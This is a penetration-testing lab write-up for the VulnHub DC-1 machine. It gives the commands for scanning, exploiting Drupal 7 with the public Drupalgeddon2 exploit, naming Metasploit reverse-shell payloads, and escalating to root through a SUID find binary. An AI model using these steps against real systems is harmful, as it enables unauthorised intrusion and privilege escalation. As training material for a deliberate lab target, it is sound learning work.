# DC-1 (VulnHub)

Target: `192.168.56.102` (Debian, Host-Only)

## Scan

```bash
sudo nmap -sn 192.168.56.0/24
nmap -sV 192.168.56.102
```

Open: `22` (OpenSSH), `80` (Apache), `111` (rpcbind).

Tried `/CHANGELOG.txt` first and got 404. Checked page source and `whatweb` instead:

```bash
curl -s http://192.168.56.102/ | grep -i generator
whatweb http://192.168.56.102/
```

Site is running **Drupal 7**.

## Foothold

Looked up Drupal 7 exploits locally and copied `44449.rb` (Drupalgeddon2 / CVE-2018-7600):

```bash
searchsploit drupal 7
searchsploit -m 44449
```

First run threw a missing gem error (`highline/import`), fixed it with:

```bash
sudo apt install -y ruby-highline
ruby 44449.rb http://192.168.56.102
```

Got a `DC-1>>` prompt as `www-data`. Read `/var/www/flag1.txt` (points toward `settings.php`).

Note: tried Metasploit `drupal_drupalgeddon2` afterwards too just to compare - the default `php/meterpreter/reverse_tcp` kept dying and reconnecting on this old PHP version. Switching payload to `php/reverse_php` avoids that loop.

## Root

Checked SUID binaries:

```bash
find / -perm -4000 -type f 2>/dev/null
```

`/usr/bin/find` has the SUID bit set. Calling `/bin/sh -p` didn't work here because Debian's `sh` (`dash`) gave `Illegal option -p`. Running commands straight through `-exec` worked:

```bash
find /var/www -maxdepth 0 -exec id \;
find /var/www -maxdepth 0 -exec cat /root/thefinalflag.txt \;
```

## Notes for next time

- Always check `whatweb` / HTML headers if `CHANGELOG.txt` isn't there.
- Old exploit scripts often miss small libs like `ruby-highline` - just read the error.
- `dash` on older Debian boxes doesn't support `-p` on `/bin/sh`.
